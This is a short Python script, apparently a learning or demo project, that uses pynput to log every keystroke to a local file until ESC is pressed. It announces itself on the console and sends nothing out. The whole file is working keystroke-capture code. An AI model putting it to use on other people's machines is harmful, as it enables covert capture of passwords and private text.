from pynput import keyboard

LOG_FILE = "keylog.txt"


def on_press(key):
    try:
        with open(LOG_FILE, "a") as file:
            if hasattr(key, "char") and key.char is not None:
                file.write(key.char)
            else:
                file.write(f"[{key.name}]")

        if key == keyboard.Key.esc:
            print("\nESC key detected. Stopping Keylogger...")
            return False

    except Exception as error:
        print(f"Error writing to log file: {error}")


if __name__ == "__main__":
    print("=== Keylogger ===")
    print("Logging keystrokes...")
    print("Press ESC to stop.\n")

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    print("Keystrokes saved to 'keylog.txt'")